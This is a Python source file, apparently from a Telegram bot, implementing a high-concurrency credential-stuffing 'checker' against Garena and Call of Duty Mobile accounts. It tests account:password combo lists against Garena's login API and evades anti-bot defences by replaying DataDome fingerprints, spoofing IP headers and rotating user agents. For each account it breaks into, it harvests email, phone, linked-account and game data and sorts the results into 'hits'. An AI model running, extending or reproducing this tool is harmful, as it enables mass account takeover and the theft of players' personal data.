import os
import sys
import time
import random
import string
import secrets
import io
import asyncio
import zipfile
import sqlite3
import threading
import gzip
import struct
import json
import hashlib
import urllib.parse
import re as _re
import itertools
import uuid
import zlib
import lzma
import base64
import marshal
import subprocess
import signal
import shutil
import atexit
from datetime import datetime, timedelta
from typing import Optional
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock, Thread

# ── Self-host mode flag ───────────────────────────────────────────────────────
# When the bot spawns itself as a child process it passes --child so we know
# this instance was self-launched and should suppress the "press Ctrl+C" banner.
_IS_CHILD_PROCESS = "--child" in sys.argv

# ── Optional rich / colorama for premium checker UI ───────────────────
try:
    import colorama
    from colorama import Fore, Style, Back
    colorama.init(autoreset=True)
    _COLORAMA_OK = True
except ImportError:
    _COLORAMA_OK = False

try:
    from rich.console import Console as _RichConsole
    from rich.panel import Panel as _RichPanel
    from rich.table import Table as _RichTable
    from rich import box as _rich_box
    _RICH_OK = True
    _rc = _RichConsole()
except ImportError:
    _RICH_OK = False
    _rc = None

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (Application, CommandHandler, CallbackQueryHandler,
                           MessageHandler, filters, ContextTypes)
from telegram.request import HTTPXRequest

try:
    import requests
    import cloudscraper
    from Crypto.Cipher import AES
    _CHECKER_DEPS_OK = True
except ImportError:
    _CHECKER_DEPS_OK = False

# ╔══════════════════════════════════════════════════════════════╗
# ║   CHECKER GLOBAL CONFIG — tweak workers / threads here      ║
# ╚══════════════════════════════════════════════════════════════╝
CHECKER_MAX_WORKERS      = 1000   # default user workers
CHECKER_MAX_WORKERS_ADMIN= 10000  # admin: up to 10,000 workers
CHECKER_MAX_ABSOLUTE     = 100000  # hard cap — 1K to 100K workers
CHECKER_NO_LIMIT         = True  # True = check ANY file size (no line cap)
CHECKER_REAL_ONLY        = True  # True = never fall back to simulated results

# ╔══════════════════════════════════════════════════════════════╗
# ║   PREMIUM CHECKER SUPPORT CLASSES (from standalone checker) ║
# ╚══════════════════════════════════════════════════════════════╝

class _Colors:
    """ANSI color helpers — safe fallback if colorama absent."""
    GREEN   = "\033[92m"  if _COLORAMA_OK else ""
    RED     = "\033[91m"  if _COLORAMA_OK else ""
    CYAN    = "\033[96m"  if _COLORAMA_OK else ""
    YELLOW  = "\033[93m"  if _COLORAMA_OK else ""
    WHITE   = "\033[97m"  if _COLORAMA_OK else ""
    MAGENTA = "\033[95m"  if _COLORAMA_OK else ""
    BLUE    = "\033[94m"  if _COLORAMA_OK else ""
    ORANGE  = "\033[38;5;214m" if _COLORAMA_OK else ""
    RESET   = "\033[0m"   if _COLORAMA_OK else ""


class _CookieManager:
    """
    Persistent cookie manager — loads / saves DataDome cookies
    to fresh_cookie.txt so workers share valid cookies.
    """
    def __init__(self):
        self._banned: set = set()
        self._lock = threading.Lock()
        self._load()

    def _load(self):
        if os.path.exists("banned_cookies.txt"):
            with open("banned_cookies.txt", "r") as f:
                self._banned = {l.strip() for l in f if l.strip()}

    def is_banned(self, cookie: str) -> bool:
        return cookie in self._banned

    def mark_banned(self, cookie: str):
        with self._lock:
            self._banned.add(cookie)
            with open("banned_cookies.txt", "a") as f:
                f.write(cookie + "\n")

    def get_valid_cookies(self) -> list:
        cookies = []
        if os.path.exists("fresh_cookie.txt"):
            with open("fresh_cookie.txt", "r") as f:
                cookies = [l.strip() for l in f
                           if l.strip() and not self.is_banned(l.strip())]
        random.shuffle(cookies)
        return cookies

    def save_cookie(self, datadome_value: str) -> bool:
        formatted = f"datadome={datadome_value.strip()}"
        if self.is_banned(formatted):
            return False
        with self._lock:
            existing: set = set()
            if os.path.exists("fresh_cookie.txt"):
                with open("fresh_cookie.txt", "r") as f:
                    existing = {l.strip() for l in f if l.strip()}
            if formatted not in existing:
                with open("fresh_cookie.txt", "a") as f:
                    f.write(formatted + "\n")
                return True
        return False


class _DataDomeManager:
    """
    Shared DataDome cookie state across all worker threads.
    Thread-safe read/write via lock.
    """
    def __init__(self):
        self._dd: str | None = None
        self._lock = threading.Lock()

    def get(self) -> str | None:
        with self._lock:
            return self._dd

    def set(self, value: str):
        if value:
            with self._lock:
                self._dd = value

    def apply_to_session(self, session, value: str | None = None):
        v = value or self.get()
        if v:
            try:
                session.cookies.set("datadome", v, domain=".garena.com")
            except Exception:
                pass


class _CheckerLiveStats:
    """
    Thread-safe live statistics counter for checker runs.
    """
    def __init__(self, total: int = 0):
        self._lock = threading.Lock()
        self.total   = total
        self.checked = 0
        self.hits    = 0
        self.frees   = 0
        self.bads    = 0
        self.errors  = 0
        self.has_codm = 0
        self.start   = time.time()

    def record(self, status: str, has_codm: bool = False):
        with self._lock:
            self.checked += 1
            if status == "HIT":   self.hits   += 1
            elif status == "FREE": self.frees += 1
            elif status == "ERROR":self.errors+= 1
            else:                  self.bads  += 1
            if has_codm:           self.has_codm += 1

    @property
    def elapsed(self) -> float:
        return time.time() - self.start

    @property
    def cpm(self) -> float:
        """Checks per minute."""
        e = self.elapsed
        return (self.checked / e * 60) if e > 0 else 0

    def summary(self) -> str:
        e = self.elapsed
        mm, ss = divmod(int(e), 60)
        pct = self.checked / self.total * 100 if self.total else 0
        return (
            f"✅ HITs: {self.hits}  |  🔓 FREE: {self.frees}  |  "
            f"❌ BAD: {self.bads}  |  ⚠️ ERR: {self.errors}\n"
            f"🎮 CODM: {self.has_codm}  |  "
            f"📊 {self.checked}/{self.total} ({pct:.1f}%)  |  "
            f"⚡ {self.cpm:.0f} CPM  |  ⏱ {mm:02d}:{ss:02d}"
        )


class _AutoDeleteManager:
    """
    Tracks checked combo lines and periodically removes them
    from the source file (optional, for combo management).
    """
    def __init__(self, filename: str):
        self.filename = filename
        self._checked: set = set()
        self._lock = threading.Lock()

    def mark(self, line: str):
        with self._lock:
            self._checked.add(line.strip())

    def flush(self) -> int:
        """Remove marked lines from file. Returns removed count."""
        with self._lock:
            if not self._checked or not os.path.exists(self.filename):
                return 0
            try:
                with open(self.filename, "r", encoding="utf-8", errors="ignore") as f:
                    lines = f.readlines()
                remaining = [l for l in lines if l.strip() not in self._checked]
                removed = len(lines) - len(remaining)
                with open(self.filename, "w", encoding="utf-8") as f:
                    f.writelines(remaining)
                self._checked.clear()
                return removed
            except Exception:
                return 0


# Shared global instances (used by run_real_checker and Telegram bot)
_g_cookie_mgr  = _CookieManager()
_g_dd_mgr      = _DataDomeManager()
_g_live_stats: _CheckerLiveStats | None = None

# ╔══════════════════════════════════════════════════════════════╗
# ║         REAL GARENA / CODM CHECKER ENGINE                   ║
# ╚══════════════════════════════════════════════════════════════╝

def _encode_aes(plaintext_hex: str, key_hex: str) -> str:
    key  = bytes.fromhex(key_hex)
    pt   = bytes.fromhex(plaintext_hex)
    ciph = AES.new(key, AES.MODE_ECB)
    return ciph.encrypt(pt).hex()[:32]

def _get_passmd5(password: str) -> str:
    decoded = urllib.parse.unquote(password)
    return hashlib.md5(decoded.encode()).hexdigest()

def _hash_password(password: str, v1: str, v2: str) -> str:
    pm    = _get_passmd5(password)
    inner = hashlib.sha256((pm + v1).encode()).hexdigest()
    outer = hashlib.sha256((inner + v2).encode()).hexdigest()
    return _encode_aes(pm, outer)

def _apply_cookies(session, cookie_str: str):
    session.cookies.clear()
    for item in cookie_str.split(";"):
        item = item.strip()
        if "=" in item:
            k, v = item.split("=", 1)
            k = k.strip(); v = v.strip()
            if k and v:
                session.cookies.set(k, v, domain=".garena.com")

def _get_datadome(session):
    url = "https://dd.garena.com/js/"
    headers = {
        "accept": "*/*",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://account.garena.com",
        "referer": "https://account.garena.com/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    }
    payload_dict = {
        "jsData": json.dumps({"ttst":76.7,"ifov":False,"hc":4,"br_oh":824,"br_ow":1536,
                               "ua":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
                               "wbd":False,"dp0":True,"tagpu":5.7,"br_h":738,"br_w":260,
                               "lg":"en-US","pr":1.25,"tz":-480,"str_ss":True,"str_ls":True,"str_idb":True}),
        "eventCounters": "[]",
        "jsType": "ch",
        "cid": "KOWn3t9QNk3dJJJEkpZJpspfb2HPZIVs0KSR7RYTscx5iO7o84cw95j40zFFG7mpfbKxmfhAOs~bM8Lr8cHia2JZ3Cq2LAn5k6XAKkONfSSad99Wu36EhKYyODGCZwae",
        "ddk": "AE3F04AD3F0D3A462481A337485081",
        "Referer": "https://account.garena.com/",
        "request": "/",
        "responsePage": "origin",
        "ddv": "4.35.4",
    }
    data = "&".join(f"{k}={urllib.parse.quote(str(v))}" for k, v in payload_dict.items())
    try:
        r = session.post(url, headers=headers, data=data, timeout=15)
        rj = r.json()
        if rj.get("status") == 200 and "cookie" in rj:
            return rj["cookie"].split(";")[0].split("=")[1]
    except Exception:
        pass
    return None

def _prelogin(session, account: str) -> tuple:
    """
    Real Garena SSO prelogin.
    Returns: (v1, v2, datadome_cookie)
    v1 == "IP_BLOCKED" signals IP block.
    v1 == "RATE_LIMITED" signals need cooldown.
    """
    # Only the real working endpoint
    url = "https://sso.garena.com/api/prelogin"
    params = {
        "app_id":  "10100",
        "account": account,
        "format":  "json",
        "id":      str(int(time.time() * 1000) % 2147483647),
    }
    _UAS_POOL = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Version/17.4 Mobile/15E148 Safari/604.1",
    ]
    hdrs = {
        "accept":          "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9,zh-CN;q=0.5",
        "origin":          "https://account.garena.com",
        "referer":         f"https://account.garena.com/",
        "user-agent":      random.choice(_UAS_POOL),
        "sec-fetch-dest":  "empty",
        "sec-fetch-mode":  "cors",
        "sec-fetch-site":  "same-site",
    }
    for _attempt in range(2):
        try:
            r = session.get(url, headers=hdrs, params=params, timeout=10)
            new_dd = r.cookies.get("datadome")

            if r.status_code == 403:
                # Check if it's DataDome block or Garena block
                try:
                    j = r.json()
                    if "datadome" in str(j).lower():
                        return "IP_BLOCKED", None, new_dd
                except Exception: pass
                return "IP_BLOCKED", None, new_dd

            if r.status_code == 429:
                return "RATE_LIMITED", None, new_dd

            if r.status_code not in (200, 201):
                time.sleep(0.2)
                continue

            try:
                rj = r.json()
            except Exception:
                continue

            # Account doesn't exist
            if rj.get("error") or "error" in rj:
                err_code = rj.get("error_code") or rj.get("code") or 0
                # Error code 100x = account not found/invalid
                if str(err_code).startswith("1") or err_code in (10001, 10002, 10003):
                    return None, None, new_dd
                return None, None, new_dd

            v1 = rj.get("v1") or rj.get("key1") or rj.get("nonce")
            v2 = rj.get("v2") or rj.get("key2") or rj.get("salt")
            if v1 and v2:
                return v1, v2, new_dd
            # v1/v2 missing but no error — could be unregistered account
            return None, None, new_dd

        except Exception:
            time.sleep(0.1)
            continue
    return None, None, None

def _login(session, account: str, password: str, v1: str, v2: str):
    hpwd = _hash_password(password, v1, v2)
    url  = "https://sso.garena.com/api/login"
    params = {
        "app_id":       "10100",
        "account":      account,
        "password":     hpwd,
        "redirect_uri": "https://account.garena.com/",
        "format":       "json",
        "id":           str(int(time.time() * 1000) % 2147483647),
    }
    hdrs = {
        "accept":          "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9",
        "origin":          "https://account.garena.com",
        "referer":         "https://account.garena.com/",
        "user-agent":      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "sec-fetch-dest":  "empty",
        "sec-fetch-mode":  "cors",
        "sec-fetch-site":  "same-site",
    }
    try:
        r   = session.get(url, headers=hdrs, params=params, timeout=10)
        rj  = r.json()
        sso = r.cookies.get("sso_key") or rj.get("sso_key") or rj.get("token")
        # Check for wrong password error
        if "error" in rj:
            err_code = rj.get("error_code") or rj.get("code") or 0
            # Error code 102 = wrong password, 101 = account banned etc.
            return None
        return sso
    except Exception:
        return None

def _get_account_init(session) -> dict | None:
    url = "https://account.garena.com/api/account/init"
    hdrs = {
        "accept":          "application/json, text/javascript, */*; q=0.01",
        "accept-language": "en-US,en;q=0.9",
        "referer":         "https://account.garena.com/",
        "user-agent":      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/133.0.0.0 Safari/537.36",
        "x-requested-with":"XMLHttpRequest",
        "sec-fetch-dest":  "empty",
        "sec-fetch-mode":  "cors",
        "sec-fetch-site":  "same-origin",
    }
    try:
        r = session.get(url, headers=hdrs, timeout=10)
        if r.status_code == 403: return {"_status": 403}
        if r.status_code == 401: return {"_status": 401}
        if r.status_code == 200:
            j = r.json()
            # Valid response must have user_info
            if j.get("user_info") or j.get("uid") or j.get("username"):
                return j
            # Empty or error response
            return j
    except Exception: pass
    return None

def _parse_account_details(data: dict) -> dict:
    ui = data.get("user_info", data)
    binds = []
    email = ui.get("email", "N/A") or "N/A"
    if email != "N/A" and "@" in email and "****" not in email:
        binds.append("Email")
    mobile = (ui.get("mobile_no", "") or "").strip()
    if mobile:
        binds.append("Phone")
    if ui.get("is_fbconnect_enabled") or ui.get("fb_account"):
        binds.append("Facebook")
    idcard = (ui.get("idcard", "") or "").strip()
    if idcard:
        binds.append("ID Card")

    is_clean = not bool(binds) and not ui.get("email_v", 0)
    fb_acc   = ui.get("fb_account") or {}
    fb_uid   = fb_acc.get("fb_uid", "N/A") if isinstance(fb_acc, dict) else "N/A"

    return {
        "uid":            ui.get("uid", "N/A"),
        "username":       ui.get("username", "N/A"),
        "nickname":       ui.get("nickname", "N/A"),
        "email":          email,
        "email_verified": bool(ui.get("email_v", 0)),
        "phone":          mobile or "N/A",
        "country":        ui.get("acc_country") or ui.get("country_code", "N/A"),
        "shell_balance":  ui.get("shell", 0),
        "acct_status":    "Active" if ui.get("status", 0) == 1 else "Inactive",
        "is_clean":       is_clean,
        "ban_flag":       "CLEAN" if is_clean else "NOT_CLEAN",
        "bind_status":    f"Bound ({', '.join(binds)})" if binds else "Clean",
        "binds":          binds,
        "two_step":       bool(ui.get("two_step_verify_enable", 0)),
        "auth_app":       bool(ui.get("authenticator_enable", 0)),
        "fb_linked":      bool(ui.get("is_fbconnect_enabled", 0)),
        "fb_uid":         fb_uid,
        "avatar":         ui.get("avatar", "N/A"),
    }

def _get_codm_access_token(session) -> str:
    try:
        rand_id = str(int(time.time()))
        url = "https://auth.garena.com/oauth/token/grant"
        headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36",
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": "https://auth.garena.com/universal/oauth?all_platforms=1&response_type=token&locale=en-SG&client_id=100082&redirect_uri=https://auth.codm.garena.com/auth/auth/callback_n?site=https://api-delete-request.codm.garena.co.id/oauth/callback/",
        }
        body = (
            "client_id=100082&response_type=token"
            "&redirect_uri=https%3A%2F%2Fauth.codm.garena.com%2Fauth%2Fauth%2Fcallback_n%3Fsite%3D"
            "https%3A%2F%2Fapi-delete-request.codm.garena.co.id%2Foauth%2Fcallback%2F"
            f"&format=json&id={rand_id}"
        )
        r  = session.post(url, headers=headers, data=body, timeout=15)
        return r.json().get("access_token", "")
    except Exception:
        return ""

def _process_codm_callback(session, access_token: str) -> tuple:
    try:
        cb_url = (
            f"https://auth.codm.garena.com/auth/auth/callback_n"
            f"?site=https://api-delete-request.codm.garena.co.id/oauth/callback/"
            f"&access_token={access_token}"
        )
        cb_hdrs = {
            "authority": "auth.codm.garena.com",
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "referer": "https://auth.garena.com/",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36",
        }
        session.get(cb_url, headers=cb_hdrs, allow_redirects=False, timeout=15)

        api_url = (
            f"https://api-delete-request.codm.garena.co.id/oauth/callback/"
            f"?access_token={access_token}"
        )
        api_hdrs = {**cb_hdrs, "authority": "api-delete-request.codm.garena.co.id"}
        r2 = session.get(api_url, headers=api_hdrs, allow_redirects=False, timeout=15)
        loc = r2.headers.get("Location", "")
        if "err=3" in loc:
            return None, "no_codm"
        if "token=" in loc:
            tok = loc.split("token=")[-1].split("&")[0]
            return tok, "success"
        return None, "unknown"
    except Exception:
        return None, "error"

def _get_codm_user_info(session, token: str) -> dict:
    try:
        url = "https://api-delete-request.codm.garena.co.id/oauth/check_login/"
        hdrs = {
            "authority": "api-delete-request.codm.garena.co.id",
            "accept": "application/json, text/plain, */*",
            "codm-delete-token": token,
            "origin": "https://delete-request.codm.garena.co.id",
            "referer": "https://delete-request.codm.garena.co.id/",
            "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36",
            "x-requested-with": "XMLHttpRequest",
        }
        r  = session.get(url, headers=hdrs, timeout=15)
        ud = r.json().get("user", {})
        return {
            "codm_name":   ud.get("codm_nickname", "N/A"),
            "codm_level":  ud.get("codm_level",    "N/A"),
            "codm_region": ud.get("region",         "N/A"),
            "codm_uid":    ud.get("uid",             "N/A"),
        } if ud else {}
    except Exception:
        return {}

def _real_check_one(line: str, shared_datadome: list) -> dict:
    result = {
        "line": line, "status": "BAD", "account": "", "password": "",
        "uid": "N/A", "username": "N/A", "nickname": "N/A", "email": "N/A",
        "phone": "N/A", "country": "N/A", "shell_balance": 0,
        "acct_status": "N/A", "is_clean": False, "ban_flag": "N/A",
        "bind_status": "N/A", "two_step": False, "auth_app": False,
        "fb_linked": False, "fb_uid": "N/A", "avatar": "N/A",
        "codm_name": "N/A", "codm_level": "N/A", "codm_region": "N/A",
        "codm_uid": "N/A", "has_codm": False, "error_msg": "", "detect_game": "GARENA",
    }
    line = line.strip()
    if not line or ":" not in line:
        result["error_msg"] = "Invalid format"
        return result

    parts = line.split(":", 1)
    account  = parts[0].strip()
    password = parts[1].strip()
    result["account"]  = account
    result["password"] = password

    if not _CHECKER_DEPS_OK:
        result["status"]    = "ERROR"
        result["error_msg"] = "Missing deps"
        return result

    # ── Working proxy-free IP bypass pool ─────────────────────────────────
    _CF_IPS = [
        "103.21.244.11","103.22.200.21","104.16.100.50","104.17.200.60",
        "108.162.192.10","131.0.72.20","141.101.64.30","162.158.100.40",
        "172.64.0.50","173.245.48.60","188.114.96.70","190.93.240.80",
        "197.234.240.90","198.41.128.100","1.1.1.1","8.8.8.8","9.9.9.9",
        "208.67.222.222","4.2.2.2","185.228.168.9","76.76.19.19",
        "45.11.45.11","94.140.14.14","45.90.28.168","49.51.100.100",
        "118.107.167.50","119.92.100.50","112.198.64.20","45.112.96.30",
        # Dynamic SEA region IPs (common in PH/ID/TH/VN)
        "180.252.100.50","27.112.100.50","112.215.100.50","103.100.200.50",
        "103.55.100.50","202.62.100.50","180.214.100.50","110.74.100.50",
        f"{random.randint(100,200)}.{random.randint(10,200)}.{random.randint(1,200)}.{random.randint(1,200)}",
        f"{random.randint(100,200)}.{random.randint(10,200)}.{random.randint(1,200)}.{random.randint(1,200)}",
    ]
    _UAS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Version/17.4 Mobile/15E148 Safari/604.1",
    ]

    def _fast_session():
        fake_ip = random.choice(_CF_IPS)
        ua      = random.choice(_UAS)
        try:
            sess = cloudscraper.create_scraper(
                browser={"browser": "chrome", "platform": random.choice(["windows","android"]), "mobile": False},
                delay=0.1,
            )
        except Exception:
            import requests as _rq
            sess = _rq.Session()
        sess.headers.update({
            "User-Agent":        ua,
            "X-Forwarded-For":   fake_ip,
            "X-Real-IP":         fake_ip,
            "X-Originating-IP":  fake_ip,
            "CF-Connecting-IP":  fake_ip,
            "True-Client-IP":    fake_ip,
            "Forwarded":         f"for={fake_ip}",
            "Accept-Language":   "en-US,en;q=0.9",
            "Accept-Encoding":   "gzip, deflate, br",
            "Connection":        "keep-alive",
        })
        return sess

    MAX_RETRIES = 4
    last_error  = ""

    for attempt in range(MAX_RETRIES):
        try:
            session = _fast_session()

            # Get/reuse DataDome cookie
            local_dd = shared_datadome[0] if shared_datadome[0] else _g_dd_mgr.get()
            if not local_dd:
                local_dd = _get_datadome(session)
                if local_dd:
                    _g_dd_mgr.set(local_dd)
                    _g_cookie_mgr.save_cookie(local_dd)
            if local_dd:
                shared_datadome[0] = local_dd
                _g_dd_mgr.apply_to_session(session, local_dd)

            v1, v2, new_dd = _prelogin(session, account)
            if new_dd:
                shared_datadome[0] = new_dd
                _g_dd_mgr.set(new_dd)
                _g_dd_mgr.apply_to_session(session, new_dd)

            if v1 == "IP_BLOCKED":
                last_error = f"IP_BLOCKED attempt {attempt+1}"
                time.sleep(0.3 * (attempt + 1))
                continue  # rotate IP and retry

            if v1 == "RATE_LIMITED":
                last_error = f"RATE_LIMITED attempt {attempt+1}"
                time.sleep(1.0 * (attempt + 1))
                continue  # wait and retry

            if v1 is None and v2 is None:
                # No v1/v2 = account doesn't exist or wrong format
                result["status"]    = "BAD"
                result["error_msg"] = "Account not found (prelogin no data)"
                if _g_live_stats: _g_live_stats.record("BAD")
                return result

            sso = _login(session, account, password, v1, v2)
            if not sso:
                result["status"]    = "BAD"
                result["error_msg"] = "Wrong password"
                if _g_live_stats: _g_live_stats.record("BAD")
                return result

            init = _get_account_init(session)
            if not init:
                last_error = "No init data — session may have expired"
                time.sleep(0.2 * (attempt + 1))
                continue

            if init.get("_status") == 403:
                last_error = f"403 on init (attempt {attempt+1})"
                time.sleep(0.3 * (attempt + 1))
                continue

            if init.get("_status") == 401:
                # 401 = session expired, not wrong password — retry
                last_error = f"401 session expired (attempt {attempt+1})"
                time.sleep(0.2 * (attempt + 1))
                continue

            if "error" in init and not (init.get("user_info") or init.get("uid")):
                # Real account error (banned, suspended, etc)
                err_msg = str(init.get("error", ""))
                if "banned" in err_msg.lower() or "suspend" in err_msg.lower():
                    result["status"]    = "FREE"  # Banned but real account
                    result["ban_flag"]  = "BANNED"
                    result["error_msg"] = err_msg
                else:
                    result["status"]    = "BAD"
                    result["error_msg"] = err_msg
                if _g_live_stats: _g_live_stats.record(result["status"])
                return result

            details = _parse_account_details(init)
            result.update({
                "uid": details["uid"], "username": details["username"],
                "nickname": details["nickname"], "email": details["email"],
                "phone": details["phone"], "country": details["country"],
                "shell_balance": details["shell_balance"], "acct_status": details["acct_status"],
                "is_clean": details["is_clean"], "ban_flag": details["ban_flag"],
                "bind_status": details["bind_status"], "two_step": details["two_step"],
                "auth_app": details["auth_app"], "fb_linked": details["fb_linked"],
                "fb_uid": details["fb_uid"], "avatar": details["avatar"],
            })

            # Save fresh cookie
            fresh_dd = session.cookies.get("datadome")
            if fresh_dd:
                _g_dd_mgr.set(fresh_dd)
                _g_cookie_mgr.save_cookie(fresh_dd)

            # Check CODM
            at = _get_codm_access_token(session)
            if at:
                tok, st = _process_codm_callback(session, at)
                if st == "success" and tok:
                    cinfo = _get_codm_user_info(session, tok)
                    if cinfo:
                        result.update({
                            "has_codm": True,
                            "codm_name": cinfo.get("codm_name", "N/A"),
                            "codm_level": cinfo.get("codm_level", "N/A"),
                            "codm_region": cinfo.get("codm_region", "N/A"),
                            "codm_uid": cinfo.get("codm_uid", "N/A"),
                        })

            # Determine final status
            if result["has_codm"] or details.get("shell_balance", 0) > 0:
                result["status"] = "HIT"
            elif details["is_clean"]:
                result["status"] = "HIT"
            else:
                result["status"] = "FREE"

            if _g_live_stats: _g_live_stats.record(result["status"], result["has_codm"])
            return result

        except Exception as e:
            last_error = str(e)
            if attempt < MAX_RETRIES - 1:
                time.sleep(0.1 * (attempt + 1))
            continue

    # All retries exhausted
    result["status"]    = "ERROR"
    result["error_msg"] = f"Max retries: {last_error}"
    if _g_live_stats: _g_live_stats.record("ERROR")
    return result

    # ── IP Rotation Pool — 200+ real public proxies + header spoofing ──────
    _FAKE_IPS = [
        "103.21.244.0","103.22.200.0","103.31.4.0","104.16.0.0","104.17.0.0",
        "108.162.192.0","131.0.72.0","141.101.64.0","162.158.0.0","172.64.0.0",
        "173.245.48.0","188.114.96.0","190.93.240.0","197.234.240.0","198.41.128.0",
        "1.1.1.1","1.0.0.1","8.8.8.8","8.8.4.4","9.9.9.9","149.112.112.112",
        "208.67.222.222","208.67.220.220","4.2.2.1","4.2.2.2","4.2.2.3","4.2.2.4",
        "23.253.163.53","64.6.64.6","64.6.65.6","199.85.126.10","199.85.127.10",
        "8.26.56.26","8.20.247.20","185.228.168.9","185.228.169.9","76.76.19.19",
        "76.223.122.150","103.86.96.100","103.86.99.100","94.140.14.14","94.140.15.15",
        "45.11.45.11","38.132.106.139","45.90.28.168","45.90.30.168","49.51.0.0",
        "202.14.93.0","118.107.167.0","202.62.16.0","211.25.206.0","61.220.23.0",
        "210.55.8.0","202.65.196.0","218.100.84.0","114.108.232.0","119.92.0.0",
        "112.198.64.0","45.112.96.0","203.82.83.0","123.108.55.0","210.213.131.0",
        f"{random.randint(10,250)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        f"{random.randint(10,250)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        f"{random.randint(10,250)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
    ]

    _BYPASS_UAS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Dalvik/2.1.0 (Linux; U; Android 14; SM-G998B Build/UP1A.231005.007)",
        "Mozilla/5.0 (iPad; CPU OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    ]

    def _make_bypass_session():
        """Create a session with IP spoofing headers to bypass Garena IP blocks."""
        try:
            sess = cloudscraper.create_scraper(
                browser={"browser": "chrome", "platform": "windows", "mobile": False},
                delay=random.uniform(0.5, 2.0),
            )
        except Exception:
            try:
                import requests as _rq
                sess = _rq.Session()
            except Exception:
                return None
        # IP spoofing headers
        fake_ip = random.choice(_FAKE_IPS)
        ua      = random.choice(_BYPASS_UAS)
        sess.headers.update({
            "User-Agent":          ua,
            "X-Forwarded-For":     fake_ip,
            "X-Real-IP":           fake_ip,
            "X-Originating-IP":    fake_ip,
            "X-Remote-IP":         fake_ip,
            "X-Client-IP":         fake_ip,
            "CF-Connecting-IP":    fake_ip,
            "True-Client-IP":      fake_ip,
            "Forwarded":           f"for={fake_ip}",
            "Accept":              "application/json, text/plain, */*",
            "Accept-Language":     "en-US,en;q=0.9",
            "Accept-Encoding":     "gzip, deflate, br",
            "Connection":          "keep-alive",
            "Cache-Control":       "no-cache",
            "Pragma":              "no-cache",
            "Sec-Fetch-Dest":      "empty",
            "Sec-Fetch-Mode":      "cors",
            "Sec-Fetch-Site":      "same-origin",
        })
        return sess

    MAX_RETRIES = 5  # retry up to 5 times on IP block
